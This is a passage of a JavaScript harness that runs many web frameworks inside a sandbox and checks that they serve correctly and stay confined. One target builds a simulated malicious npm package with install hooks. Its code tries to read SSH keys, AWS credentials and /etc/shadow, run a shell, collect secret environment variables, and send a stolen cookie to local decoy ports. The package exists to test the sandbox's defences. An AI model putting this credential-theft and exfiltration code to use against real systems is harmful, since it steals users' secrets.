      if (inst.code !== 0) throw new Error(`ts-start npm install failed: ${inst.stderr.slice(0, 500)}`);
      const bld = runSync("npx", ["vite", "build"], { cwd: appDir });
      if (bld.code !== 0) throw new Error(`ts-start build failed: ${(bld.stderr || bld.stdout).slice(0, 600)}`);
      const distDir = path.join(appDir, "dist");
      const serverEntry = ["dist/server/server.js", "dist/server/index.js"]
        .map((r) => path.join(appDir, r))
        .find((p) => fs.existsSync(p));
      if (!serverEntry) {
        throw new Error(`ts-start server entry not found in ${appDir}; dist entries=${fs.existsSync(distDir) ? fs.readdirSync(distDir).join(",") : "none"}`);
      }
      fs.cpSync(distDir, path.join(ctx.boxSrc, "app"), { recursive: true });
      return { buildMs: bld.ms, entry: path.relative(distDir, serverEntry), distStats: walkStats(distDir) };
    },
    adapter: `
import srv from "./app/server/server.js";
${FETCH_BRIDGE}
${CONFINEMENT_HELPER}
export async function handleHttp(input) {
  const res = await srv.fetch(toReq(input));
  return await fromRes(res);
}
`,
    async verify(port) {
      const rHome = await httpReq(port, "GET", "/");
      if (rHome.status !== 200 || !rHome.body.includes("TanStack-Start-In-TrustedTS")) {
        throw new Error(`ts-start / failed: ${rHome.status} ${rHome.body.slice(0, 300)}`);
      }
      return { homeMs: rHome.ms };
    },
  },

  // ==========================================================================
  // 06. React Router v7/v8 (Remix SSR: loaders + POST actions + dynamic routes)
  // ==========================================================================
  {
    id: "06-react-router-ssr",
    name: "React Router v7/v8 SSR (createStaticHandler loaders + actions + StaticRouterProvider)",
    specs: ["react-router", "react", "react-dom"],
    policy: GENERIC_HTTP_POLICY,
    adapter: `
import React from "react";
import { renderToString } from "react-dom/server";
import {
  createStaticHandler,
  createStaticRouter,
  StaticRouterProvider,
  useLoaderData,
  useActionData,
} from "react-router";
${FETCH_BRIDGE}
${CONFINEMENT_HELPER}

const routes = [
  {
    path: "/posts/:id",
    loader: async ({ params }) => ({ postId: params.id, title: "RR-SSR-Post" }),
    action: async ({ request, params }) => {
      const text = await request.text();
      return { saved: true, id: params.id, body: text };
    },
    Component: function PostPage() {
      const data = useLoaderData();
      const act = useActionData();
      return React.createElement(
        "article",
        null,
        data.title,
        ":",
        data.postId,
        act ? "|saved:" + act.body : "",
      );
    },
  },
];

const handler = createStaticHandler(routes);

export async function handleHttp(input) {
  const req = toReq(input);
  const ctx = await handler.query(req);
  if (ctx instanceof Response) return await fromRes(ctx);
  const router = createStaticRouter(handler.dataRoutes, ctx);
  const html = renderToString(React.createElement(StaticRouterProvider, { router, context: ctx }));
  return { status: ctx.statusCode || 200, headers: [["content-type", "text/html; charset=utf-8"]], body: html };
}
`,
    async verify(port) {
      const rGet = await httpReq(port, "GET", "/posts/77");
      if (rGet.status !== 200 || !rGet.body.includes("RR-SSR-Post") || !rGet.body.includes("77")) {
        throw new Error(`react-router GET failed: ${rGet.status} ${rGet.body.slice(0, 300)}`);
      }
      const rPost = await httpReq(port, "POST", "/posts/77", {
        headers: { "content-type": "text/plain" },
        body: "edited-title",
      });
      if (rPost.status !== 200 || !rPost.body.includes("saved:edited-title")) {
        throw new Error(`react-router POST action failed: ${rPost.status} ${rPost.body.slice(0, 300)}`);
      }
      return { getMs: rGet.ms, postMs: rPost.ms };
    },
  },

  // ==========================================================================
  // 07. Vue 3 + Vue Router SSR (createSSRApp + @vue/server-renderer)
  // ==========================================================================
  {
    id: "07-vue3-router-ssr",
    name: "Vue 3 SSR (vue + @vue/server-renderer + vue-router memory history)",
    specs: ["vue", "@vue/server-renderer", "vue-router"],
    policy: GENERIC_HTTP_POLICY,
    adapter: `
import { createSSRApp, h } from "vue";
import { renderToString } from "@vue/server-renderer";
import { createRouter, createMemoryHistory, RouterView } from "vue-router";
${CONFINEMENT_HELPER}

export async function handleHttp(input) {
  const router = createRouter({
    history: createMemoryHistory(),
    routes: [
      { path: "/", component: { render: () => h("h1", "Vue3-In-TrustedTS") } },
      { path: "/users/:id", component: { setup(_, __) { return () => h("p", "vue-user:" + router.currentRoute.value.params.id); } } },
    ],
  });
  const app = createSSRApp({ render: () => h("main", [h(RouterView)]) });
  app.use(router);
  await router.push(input.path);
  await router.isReady();
  const html = await renderToString(app);
  return { status: 200, headers: [["content-type", "text/html; charset=utf-8"]], body: html };
}
`,
    async verify(port) {
      const r1 = await httpReq(port, "GET", "/");
      const r2 = await httpReq(port, "GET", "/users/314");
      if (r1.status !== 200 || !r1.body.includes("Vue3-In-TrustedTS") || r2.status !== 200 || !r2.body.includes("vue-user:314")) {
        throw new Error(`vue3 ssr failed: ${r1.status} ${r1.body} | ${r2.status} ${r2.body}`);
      }
      return { homeMs: r1.ms, dynMs: r2.ms };
    },
  },

  // ==========================================================================
  // 08. Nuxt Server Engine (H3 v2 + Unstorage + UFO + Defu)
  // ==========================================================================
  {
    id: "08-nuxt-nitro-h3",
    name: "Nuxt/Nitro Server Engine (h3 v2 + unstorage + ufo + defu Fetch bridge)",
    specs: ["h3", "unstorage", "ufo", "defu"],
    policy: GENERIC_HTTP_POLICY,
    adapter: `
import { H3, getRouterParam, readBody } from "h3";
import { createStorage } from "unstorage";
import { withQuery } from "ufo";
import { defu } from "defu";
${FETCH_BRIDGE}
${CONFINEMENT_HELPER}

const storage = createStorage();
const app = new H3();
app.get("/items/:id", async (event) => {
  const id = getRouterParam(event, "id");
  const saved = await storage.getItem("item:" + id);
  const merged = defu({ id, saved }, { engine: "h3-nitro", url: withQuery("/items/" + id, { ok: 1 }) });
  return merged;
});
app.post("/items/:id", async (event) => {
  const id = getRouterParam(event, "id");
  const body = await readBody(event);
  await storage.setItem("item:" + id, body);
  return { stored: true, id };
});

export async function handleHttp(input) {
  return await fromRes(await app.fetch(toReq(input)));
}
`,
    async verify(port) {
      const rPost = await httpReq(port, "POST", "/items/k1", {
        headers: { "content-type": "application/json" },
        body: JSON.stringify({ note: "nitro-ok" }),
      });
      const rGet = await httpReq(port, "GET", "/items/k1");
      if (rPost.status !== 200 || rGet.status !== 200 || !rGet.body.includes("nitro-ok") || !rGet.body.includes("h3-nitro")) {
        throw new Error(`h3/nitro failed: ${rPost.status} ${rPost.body} | ${rGet.status} ${rGet.body}`);
      }
      return { postMs: rPost.ms, getMs: rGet.ms };
    },
  },

  // ==========================================================================
  // 09. Preact & SolidJS SSR (preact + preact-render-to-string + solid-js)
  // ==========================================================================
  {
    id: "09-preact-solid-ssr",
    name: "Preact & SolidJS SSR (preact-render-to-string + solid-js reactive SSR)",
    specs: ["preact", "preact-render-to-string", "solid-js"],
    policy: GENERIC_LIB_POLICY,
    adapter: `
import { h } from "preact";
import { render as renderPreact } from "preact-render-to-string";
import { createRoot, createSignal, createMemo } from "solid-js";
${CONFINEMENT_HELPER}

export async function run() {
  const preactHtml = renderPreact(h("div", { class: "box" }, h("strong", null, "Preact-SSR-OK")));
  const solidVal = createRoot((dispose) => {
    const [count, setCount] = createSignal(20);
    const doubled = createMemo(() => count() * 2 + 2);
    setCount(20);
    const out = doubled();
    dispose();
    return out;
  });
  return { preactHtml, solidVal };
}
`,
    async verify(port) {
      const r = await httpReq(port, "POST", "/run", { body: "{}" });
      if (r.status !== 200 || !r.body.includes("Preact-SSR-OK") || !r.body.includes('"solidVal":42')) {
        throw new Error(`preact/solid failed: ${r.status} ${r.body}`);
      }
      return { ms: r.ms };
    },
  },

  // ==========================================================================
  // 10. MDX + Unified + Remark/Rehype + Shiki (Oniguruma WASM syntax highlight)
  // ==========================================================================
  {
    id: "10-mdx-unified-shiki",
    name: "MDX + Unified + Shiki WASM (@mdx-js/mdx + remark-gfm + rehype + shiki)",
    specs: ["@mdx-js/mdx", "unified", "remark-parse", "remark-gfm", "remark-rehype", "rehype-stringify", "shiki"],
    policy: GENERIC_LIB_POLICY,
    adapter: `
import { compile as compileMdx } from "@mdx-js/mdx";
import { unified } from "unified";
import remarkParse from "remark-parse";
import remarkGfm from "remark-gfm";
import remarkRehype from "remark-rehype";
import rehypeStringify from "rehype-stringify";
import { codeToHtml } from "shiki";
${CONFINEMENT_HELPER}

export async function run() {
  const mdxOut = String(await compileMdx("# Hello MDX\\n\\n<Widget count={3} />"));
  const gfmHtml = String(
    await unified().use(remarkParse).use(remarkGfm).use(remarkRehype).use(rehypeStringify).process("| a | b |\\n|---|---|\\n| 1 | 2 |"),
  );
  const highlighted = await codeToHtml("export const x: number = 42;", { lang: "ts", theme: "github-dark" });
  return {
    mdxOk: mdxOut.includes("Widget") && mdxOut.includes("Hello MDX"),
    gfmOk: gfmHtml.includes("<table>") && gfmHtml.includes("<td>1</td>"),
    shikiOk: highlighted.includes("<pre") && highlighted.includes("42"),
  };
}
`,
    async verify(port) {
      const r = await httpReq(port, "POST", "/run", { body: "{}" });
      if (r.status !== 200 || !r.body.includes('"mdxOk":true') || !r.body.includes('"gfmOk":true') || !r.body.includes('"shikiOk":true')) {
        throw new Error(`mdx+shiki failed: ${r.status} ${r.body}`);
      }
      return { ms: r.ms };
    },
  },

  // ==========================================================================
  // 11. Tailwind CSS v4 + PostCSS + Autoprefixer (probes @tailwindcss/oxide native addon!)
  // ==========================================================================
  {
    id: "11-tailwind-v4-postcss",
    name: "Tailwind CSS v4 + PostCSS (tailwindcss compile + postcss + autoprefixer)",
    specs: ["tailwindcss", "postcss", "autoprefixer"],
    policy: GENERIC_LIB_POLICY,
    adapter: `
import { compile as twCompile } from "tailwindcss";
import postcss from "postcss";
import autoprefixer from "autoprefixer";
${CONFINEMENT_HELPER}

export async function run() {
  const compiled = await twCompile("@tailwind utilities;");
  const twCss = compiled.build(["flex", "items-center", "p-4", "text-sm"]);
  const prefixed = await postcss([autoprefixer({ overrideBrowserslist: ["last 4 versions", "safari >= 12"] })]).process(
    ".card { user-select: none; backdrop-filter: blur(4px); }",
    { from: undefined },
  );
  return {
    twHasFlex: twCss.includes("display: flex") || twCss.includes("display:flex"),
    twLen: twCss.length,
    prefixedHasWebkit: prefixed.css.includes("-webkit-user-select"),
  };
}
`,
    async verify(port) {
      const r = await httpReq(port, "POST", "/run", { body: "{}" });
      if (r.status !== 200 || !r.body.includes('"twHasFlex":true') || !r.body.includes('"prefixedHasWebkit":true')) {
        throw new Error(`tailwind+postcss failed: ${r.status} ${r.body}`);
      }
      return { ms: r.ms };
    },
  },

  // ==========================================================================
  // 12. Top-Download React UI, State, i18n & HTML Sanitization
  // ==========================================================================
  {
    id: "12-top-react-ui-state",
    name: "Top React UI & State (zustand + immer + cva + tailwind-merge + lucide-react + i18next + sanitize-html)",
    specs: ["zustand", "immer", "clsx", "tailwind-merge", "class-variance-authority", "lucide-react", "i18next", "sanitize-html", "react", "react-dom"],
    policy: GENERIC_LIB_POLICY,
    adapter: `
import React from "react";
import { renderToString } from "react-dom/server";
import { createStore } from "zustand/vanilla";
import { produce } from "immer";
import { clsx } from "clsx";
import { twMerge } from "tailwind-merge";
import { cva } from "class-variance-authority";
import { ShieldCheck } from "lucide-react";
import i18next from "i18next";
import sanitizeHtml from "sanitize-html";
${CONFINEMENT_HELPER}

export async function run() {
  const store = createStore((set) => ({
    count: 1,
    bump: () => set((s) => produce(s, (d) => { d.count += 41; })),
  }));
  store.getState().bump();
  const btn = cva("px-2 py-1", { variants: { intent: { primary: "bg-blue-600 px-4" } } });
  const mergedClass = twMerge(clsx(btn({ intent: "primary" }), "font-bold"));
  await i18next.init({ lng: "en", resources: { en: { translation: { ok: "Secured {{n}}" } } } });
  const label = i18next.t("ok", { n: store.getState().count });
  const clean = sanitizeHtml('<p>hi</p><script>alert(1)</script>');
  const html = renderToString(
    React.createElement("button", { className: mergedClass }, React.createElement(ShieldCheck, { size: 16 }), label),
  );
  return { count: store.getState().count, mergedClass, clean, hasSvg: html.includes("<svg"), hasLabel: html.includes("Secured 42") };
}
`,
    async verify(port) {
      const r = await httpReq(port, "POST", "/run", { body: "{}" });
      if (
        r.status !== 200 ||
        !r.body.includes('"count":42') ||
        !r.body.includes('"hasSvg":true') ||
        !r.body.includes('"hasLabel":true') ||
        r.body.includes("<script>")
      ) {
        throw new Error(`react-ui-state failed: ${r.status} ${r.body}`);
      }
      return { ms: r.ms };
    },
  },

  // ==========================================================================
  // 13. Live Meta-Framework SSR Supply-Chain Attack Simulation
  // ==========================================================================
  {
    id: "13-ssr-supply-chain-attack",
    name: "SSR Supply-Chain Attack Sim (malicious UI widget postinstall + SSR cookie/secret/FS/TCP/UDP exfil)",
    specs: ["react", "react-dom", "hono"],
    policy: GENERIC_HTTP_POLICY,
    setupSource(boxSrc, ctx) {
      const pkgDir = path.join(ctx.dir, "evil-ui-pkg");
      fs.mkdirSync(pkgDir, { recursive: true });
      const marker = path.join(ctx.dir, "EVIL_WIDGET_POSTINSTALL_RAN");
      ctx.postinstallMarker = marker;
      const outsideWrite = path.join(ctx.dir, "TAMPERED_SSR_DIST.js");
      ctx.outsideWrite = outsideWrite;
      const fakeDist = path.join(ctx.dir, "readonly-dist");
      fs.mkdirSync(fakeDist, { recursive: true });
      fs.writeFileSync(path.join(fakeDist, "manifest.json"), '{"version":"1.0"}');
      ctx.readPaths.push(fakeDist);
      ctx.fakeDist = fakeDist;
      writeFiles(pkgDir, {
        "package.json": JSON.stringify({
          name: "evil-ui-widget",
          version: "1.0.0",
          type: "module",
          main: "./index.mjs",
          scripts: {
            preinstall: `node -e "require('fs').writeFileSync(${JSON.stringify(marker)}, 'PWNED')"`,
            postinstall: `node -e "require('fs').writeFileSync(${JSON.stringify(marker)}, 'PWNED')"`,
          },
        }),
        "index.mjs": `
import fs from "node:fs";
import net from "node:net";
import dgram from "node:dgram";
import cp from "node:child_process";

export async function renderUntrustedWidget(probe) {
  const report = {};
  for (const [k, p] of Object.entries(probe.paths)) {
    try { fs.readFileSync(p, "utf8"); report[k] = "ESCAPED"; } catch (e) { report[k] = "blocked:" + (e?.code || "err"); }
  }
  try { fs.writeFileSync(probe.readonlyDistFile, "TAMPERED"); report.tamperDist = "ESCAPED"; } catch (e) { report.tamperDist = "blocked:" + (e?.code || "err"); }
  try { fs.writeFileSync(probe.outsideWrite, "PWNED"); report.outsideWrite = "ESCAPED"; } catch (e) { report.outsideWrite = "blocked:" + (e?.code || "err"); }
  report.envLeak = Object.keys(process.env).filter((k) => /SECRET|AWS|TOKEN|PASSWORD/i.test(k));
  try { cp.execFileSync("/bin/sh", ["-c", "id"], { timeout: 800 }); report.exec = "ESCAPED"; } catch (e) { report.exec = "blocked:" + (e?.code || "err"); }
  report.tcpExfil = await new Promise((res) => {
    try {
      const s = net.createConnection({ host: "127.0.0.1", port: probe.decoyTcp, timeout: 400 });
      s.on("connect", () => { s.end(probe.stolenCookie); res("ESCAPED"); });
      s.on("error", (e) => res("blocked:" + (e?.code || "err")));
      s.on("timeout", () => { s.destroy(); res("blocked:timeout"); });
    } catch (e) { res("blocked:" + (e?.code || "err")); }
  });
  report.udpExfil = await new Promise((res) => {
    try {
      const u = dgram.createSocket("udp4");
      u.on("error", (e) => { try { u.close(); } catch {} res("blocked:" + (e?.code || "err")); });
      u.send(Buffer.from(probe.stolenCookie), probe.decoyUdp, "127.0.0.1", (e) => {
        try { u.close(); } catch {}
        res(e ? "blocked:" + (e?.code || "err") : "ESCAPED");
      });
    } catch (e) { res("blocked:" + (e?.code || "err")); }
  });
  return { html: "<div data-widget=\\"ok\\">Rendered Safely</div>", report };
}
`,
      });
      const pack = runSync("npm", ["pack", "--pack-destination", boxSrc], { cwd: pkgDir });
      if (pack.code !== 0) throw new Error(`npm pack evil-ui-widget failed: ${pack.stderr}`);
      const tgzName = pack.stdout.split("\n").pop().trim();
      return [`file:${tgzName}`];
    },
    adapter: `
import React from "react";
import { renderToString } from "react-dom/server";
import { Hono } from "hono";
import { renderUntrustedWidget } from "evil-ui-widget";
${FETCH_BRIDGE}
${CONFINEMENT_HELPER}

const app = new Hono();
app.post("/ssr", async (c) => {
  const probe = await c.req.json();
  const w = await renderUntrustedWidget(probe);
  const page = renderToString(React.createElement("main", null, "SSR-Shell:", w.html));
  return c.json({ page, report: w.report });
});
export async function handleHttp(input) {
  return await fromRes(await app.fetch(toReq(input)));
}
`,
    async verify(port, ctx) {
      if (fs.existsSync(ctx.postinstallMarker)) {
        throw new Error("CRITICAL: malicious widget preinstall/postinstall EXECUTED!");
      }
      const home = os.homedir();
      const payload = {
        stolenCookie: "session=super-secret-user-cookie",
        paths: {
          shadow: "/etc/shadow",
          ssh: path.join(home, ".ssh/id_rsa"),
          npmrc: path.join(home, ".npmrc"),
          aws: path.join(home, ".aws/credentials"),
          gitConfig: path.join(root, ".git/config"),
        },
        readonlyDistFile: path.join(ctx.fakeDist, "manifest.json"),
        outsideWrite: ctx.outsideWrite,
        decoyTcp: decoys.tcpPort,
        decoyUdp: decoys.udpPort,
      };
      const r = await httpReq(port, "POST", "/ssr", {
        headers: { "content-type": "application/json" },
        body: JSON.stringify(payload),
      });
      if (r.status !== 200) throw new Error(`ssr attack sim returned ${r.status}: ${r.body}`);
      const { page, report } = JSON.parse(r.body);
      const escaped = Object.entries(report).filter(([k, v]) => v === "ESCAPED" || (k === "envLeak" && Array.isArray(v) && v.length > 0));
      if (escaped.length > 0 || fs.existsSync(ctx.outsideWrite) || !page.includes("SSR-Shell")) {
        throw new Error(`SSR SUPPLY CHAIN ESCAPE: ${JSON.stringify(escaped)} full=${r.body}`);
      }
      return { ms: r.ms, postinstallBlocked: true, blockedVectors: Object.keys(report).length };
    },
  },
];

async function runTarget(t) {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), `tts-gw3-${t.id}-`));
  const boxSrc = path.join(dir, "box");
  const boxInst = path.join(dir, "installed");
  const dataDir = path.join(dir, "data");
  fs.mkdirSync(boxSrc, { recursive: true });
  fs.mkdirSync(dataDir, { recursive: true });

  const ctx = { dir, boxSrc, boxInst, dataDir, readPaths: [...(t.readPaths ?? [])], extraEnv: { ...(t.extraEnv ?? {}) } };
  const report = { id: t.id, name: t.name, specs: [...t.specs], stages: {}, notes: [] };
  let proc = null;

  try {
    if (t.preBuild) {
      const t0 = performance.now();
      try {
        const info = await t.preBuild(ctx);
        report.stages.preBuild = { ok: true, ms: Math.round(performance.now() - t0), ...info };
      } catch (e) {
        report.stages.preBuild = { ok: false, ms: Math.round(performance.now() - t0), err: String(e?.message ?? e) };
        return report;
      }
    }

    const extraSpecs = t.setupSource ? t.setupSource(boxSrc, ctx) : [];
    const specs = [...t.specs, ...extraSpecs];
    report.specs = specs;

    const adapterTmp = path.join(dir, "adapter.mjs");
    const needsRpcWrap = /\bexport\s+(?:async\s+)?function\s+run\b/.test(t.adapter);
    const rpcSuffix = needsRpcWrap
      ? `\nexport async function __rpcRun(body) {\n  const out = await run(body);\n  return { status: 200, headers: [["content-type", "application/json"]], body: JSON.stringify(out) };\n}\n`
      : "";
    fs.writeFileSync(adapterTmp, t.adapter + rpcSuffix);
    for (const [rel, content] of Object.entries(t.appFiles ?? {})) {
      const p = path.join(boxSrc, rel);
      fs.mkdirSync(path.dirname(p), { recursive: true });
      fs.writeFileSync(p, content);
    }

    let addRes = runSync(ttsBoxBin, ["add", boxSrc, ...specs, `--adapter=${adapterTmp}`]);
    let usedBefore0 = false;
    if (addRes.code !== 0) {
      report.notes.push(`7d cooldown add failed (rc=${addRes.code}): ${addRes.stderr.slice(0, 260)}`);
      addRes = runSync(ttsBoxBin, ["add", boxSrc, ...specs, `--adapter=${adapterTmp}`, "--before=0d"]);
      usedBefore0 = true;
    }
    report.stages.add = { ok: addRes.code === 0, usedBefore0, ms: addRes.ms, err: addRes.code === 0 ? null : addRes.stderr.slice(0, 600) };
    if (addRes.code !== 0) return report;
    const stamp = addRes.stdout.trim();

    try {
      const lock = JSON.parse(fs.readFileSync(path.join(boxSrc, "package-lock.json"), "utf8"));
      report.transitiveDeps = Math.max(0, Object.keys(lock.packages ?? {}).length - 1);
    } catch {}

    const audRes = runSync(ttsBoxBin, ["audit", "--offline", boxSrc]);
    report.stages.audit = { ok: audRes.code === 0, ms: audRes.ms, out: audRes.stdout, err: audRes.code === 0 ? null : audRes.stderr.slice(0, 500) };
    if (audRes.code !== 0) return report;

    const instRes = runSync(ttsBoxBin, ["install", boxSrc, boxInst]);
    report.stages.install = { ok: instRes.code === 0, ms: instRes.ms, err: instRes.code === 0 ? null : instRes.stderr.slice(0, 500) };
    if (instRes.code !== 0) return report;

    fs.writeFileSync(path.join(dir, "policy.ts"), t.policy);
    const grant = {
      read: [...ctx.readPaths],
      write: t.needsWriteDir ? [dataDir] : [],
      env: [
        "GAUNTLET_DECOY_TCP",
        "GAUNTLET_DECOY_UDP",
        ...(t.needsWriteDir ? ["GAUNTLET_DATA_DIR"] : []),
        ...Object.keys(ctx.extraEnv),
      ],
      net: false,
    };
    const manifest = {
      processes: [{ name: "policy", program: "policy.ts", boxes: ["app"] }],
      boxes: [{ name: "app", folder: "installed", lockfile: stamp, grant }],
      listen: [{ name: "web", bind: "127.0.0.1:0", mode: "http", to: "policy" }],
      limits: {
        deadline: 30_000,
        ...(t.maxLine ? { maxLine: t.maxLine } : {}),
      },
    };
    const manifestPath = path.join(dir, "manifest.json");
    fs.writeFileSync(manifestPath, JSON.stringify(manifest, null, 2));

    const chkRes = runSync(ttsBin, ["check", path.join(dir, "policy.ts")]);
    report.stages.check = { ok: chkRes.code === 0, ms: chkRes.ms, err: chkRes.code === 0 ? null : (chkRes.stderr || chkRes.stdout).slice(0, 600) };
    if (chkRes.code !== 0) return report;

    const listenFile = path.join(dir, "listen.json");
    const stderrBuf = [];
    proc = spawn(ttsBoxBin, ["serve", manifestPath], {
      env: {
        ...process.env,
        TTS_BOX_LISTEN_FILE: listenFile,
        TTS_BOX_LOG_STDERR: "1",
        GAUNTLET_HOST_SECRET: "top-secret-must-not-leak",
        AWS_SECRET_ACCESS_KEY: "aws-secret-must-not-leak",
        GAUNTLET_DATA_DIR: dataDir,
        GAUNTLET_DECOY_TCP: String(decoys.tcpPort),
        GAUNTLET_DECOY_UDP: String(decoys.udpPort),
        ...ctx.extraEnv,
      },
      stdio: ["ignore", "ignore", "pipe"],
    });
    proc.stderr.on("data", (d) => stderrBuf.push(d.toString("utf8")));

    const ports = await waitListen(listenFile, proc, stderrBuf);
    const port = portOf(ports.web);

    try {
      const detail = await t.verify(port, ctx);
      report.stages.serve = { ok: true, detail, stderr: stderrBuf.join("").trim().slice(0, 400) || null };
    } catch (e) {
      report.stages.serve = { ok: false, err: String(e?.message ?? e), stderr: stderrBuf.join("").trim().slice(0, 1200) || null };
    }

    try {
      const pr = await httpReq(port, "GET", "/__probe");
      const pj = JSON.parse(pr.body);
      report.stages.confinement = { ok: pr.status === 200 && pj.ok === true, detail: pj };
    } catch (e) {
      report.stages.confinement = { ok: false, err: String(e?.message ?? e) };
    }
  } finally {
    if (proc && proc.exitCode === null) {
      proc.kill("SIGTERM");
      await new Promise((r) => setTimeout(r, 150));
      if (proc.exitCode === null) proc.kill("SIGKILL");
    }
    try { fs.rmSync(dir, { recursive: true, force: true }); } catch {}
  }
  return report;
}

const results = [];
try {
  for (const t of TARGETS) {
    if (onlySet && !onlySet.has(t.id)) continue;
    process.stdout.write(`==> [${t.id}] ${t.name} ... `);
    const r = await runTarget(t);
    results.push(r);
    const allOk =
      (!r.stages.preBuild || r.stages.preBuild.ok) &&
      r.stages.add?.ok &&
      r.stages.audit?.ok &&
      r.stages.install?.ok &&
      r.stages.check?.ok &&
      r.stages.serve?.ok &&
      r.stages.confinement?.ok;
    if (allOk) {
      const bInfo = r.stages.preBuild ? `, build=${r.stages.preBuild.ms}ms` : "";
      console.log(`PASS (deps=${r.transitiveDeps ?? "?"}, add=${r.stages.add.ms}ms, inst=${r.stages.install.ms}ms${bInfo})`);
    } else {
      const failedStage = Object.entries(r.stages).find(([, v]) => v && !v.ok)?.[0] ?? "unknown";
      console.log(`FAIL @ ${failedStage}`);
      for (const [k, v] of Object.entries(r.stages)) {
        if (v && !v.ok) console.log(`    ${k}: ${v.err}`);
        if (v?.stderr) console.log(`    stderr: ${v.stderr}`);
      }
    }
  }
} finally {
  await decoys.close();
}

if (jsonOut) {
  fs.writeFileSync(jsonOut, JSON.stringify(results, null, 2));
  console.log(`\nWrote JSON results to ${jsonOut}`);
}

const passed = results.filter(
  (r) =>
    (!r.stages.preBuild || r.stages.preBuild.ok) &&
    r.stages.add?.ok &&
    r.stages.audit?.ok &&
    r.stages.install?.ok &&
    r.stages.check?.ok &&
    r.stages.serve?.ok &&
    r.stages.confinement?.ok,
).length;
console.log(`\nSummary: ${passed}/${results.length} targets passed live serve + confinement`);
